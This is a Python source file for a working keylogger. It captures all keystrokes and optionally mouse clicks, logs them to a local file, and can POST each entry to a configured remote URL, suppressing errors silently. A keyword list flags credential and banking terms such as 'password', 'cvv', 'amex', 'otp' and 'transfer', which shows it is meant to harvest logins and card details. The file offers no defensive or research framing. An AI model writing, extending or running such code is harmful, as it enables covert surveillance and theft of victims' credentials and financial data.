from datetime import datetime
import json
from pathlib import Path
import pynput
import requests

SCRIPT_DIR = Path(__file__).parent.resolve()
CONFIG_PATH = SCRIPT_DIR / "config.json"

with open(CONFIG_PATH, "r") as config_file:
  config = json.load(config_file)

log_cfg = config["logging"]
flush_on_delimiter = log_cfg["flush_on_delimiter"]
new_line_per_delimiter = log_cfg["new_line_per_delimiter"]

enable_mouse_clicks = log_cfg.get("enable_mouse_clicks", True)
enable_mouse_scroll = log_cfg.get("enable_mouse_scroll", False)
network_url = log_cfg.get("network_transmission_url", None)

output_dir = (
    Path(log_cfg["output_directory"])
    if log_cfg["output_directory"]
    else SCRIPT_DIR
)
log_file_path = output_dir / log_cfg["filename"]

keyboard = pynput.keyboard
SpecialKey = keyboard.Key
key_buffer = []

# --- EXPANDED TARGET KEYWORDS ADDED HERE ---
TARGET_TRIGGERS = [
    "login",
    "signin",
    "email",
    "username",
    "user@",
    "password",
    "passcode",
    "amex",
    "american express",
    "card",
    "cvv",
    "otp",
    "pin",
    "transfer",
    "balance",
    "auth",
]

DELIMITER_KEYS = (
    SpecialKey.backspace,
    SpecialKey.space,
    SpecialKey.enter,
    SpecialKey.esc,
    SpecialKey.cmd,
)

KEY_MAP = {
    SpecialKey.space: " ",
    SpecialKey.enter: "\n",
    SpecialKey.backspace: " [BACKSPACE] ",
    SpecialKey.tab: " [TAB] ",
    SpecialKey.caps_lock: " [CAPS_LOCK] ",
    SpecialKey.shift: " [SHIFT] ",
    SpecialKey.shift_r: " [SHIFT] ",
    SpecialKey.ctrl: " [CTRL] ",
    SpecialKey.ctrl_r: " [CTRL] ",
    SpecialKey.alt: " [ALT] ",
    SpecialKey.alt_gr: " [ALT] ",
    SpecialKey.delete: " [DELETE] ",
    SpecialKey.esc: " [ESC] ",
}


def get_timestamp() -> str:
  """Generates a formatted ISO timestamp for event tracking."""
  return datetime.now().strftime("[%Y-%m-%d %H:%M:%S]")


def convert_key_to_str(key) -> str:
  if key in KEY_MAP:
    return KEY_MAP[key]
  if hasattr(key, "char") and key.char is not None:
    return key.char
  key_name = str(key).replace("Key.", "").upper()
  return f" [{key_name}] "


def save_to_log(text_data: str):
  timestamped_data = f"{get_timestamp()} {text_data}"
  print(timestamped_data, end="")

  # Plain text local file write
  with open(log_file_path, "a", encoding="utf-8") as file:
    file.write(timestamped_data)

  # Optional network transmission
  if network_url:
    try:
      requests.post(
          network_url, json={"log": timestamped_data}, timeout=2
      )
    except requests.RequestException:
      pass


# --- UPDATED TRIGGER CHECKER TO SCAN ALL TARGET KEYWORDS ---
def check_for_triggers(buffer_text: str):
  text_lower = buffer_text.lower()
  for trigger in TARGET_TRIGGERS:
    if trigger in text_lower:
      save_to_log(f"\n[EVENT TRIGGER: '{trigger}' keyword detected]\n")
      break


def on_press(key):
  global key_buffer

  key_str = convert_key_to_str(key)
  key_buffer.append(key_str)

  current_text = "".join(key_buffer)
  check_for_triggers(current_text)

  if flush_on_delimiter and (key not in DELIMITER_KEYS):
    return

  if new_line_per_delimiter:
    key_buffer.append("\n")

  log_payload = "".join(key_buffer)
  save_to_log(log_payload)

  if new_line_per_delimiter or not flush_on_delimiter:
    key_buffer.clear()


# --- Mouse Event Handlers ---
def on_click(x, y, button, pressed):
  if not enable_mouse_clicks:
    return
  state = "PRESSED" if pressed else "RELEASED"
  save_to_log(f" [MOUSE_CLICK: {button.name.upper()} {state} at ({x}, {y})] \n")


def on_scroll(x, y, dx, dy):
  if not enable_mouse_scroll:
    return
  direction = "UP" if dy > 0 else "DOWN"
  save_to_log(f" [MOUSE_SCROLL: {direction} at ({x}, {y})] \n")


# --- Main Execution ---
if __name__ == "__main__":
  mouse_listener = pynput.mouse.Listener(
      on_click=on_click if enable_mouse_clicks else None,
      on_scroll=on_scroll if enable_mouse_scroll else None,
  )
  mouse_listener.start()

  with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
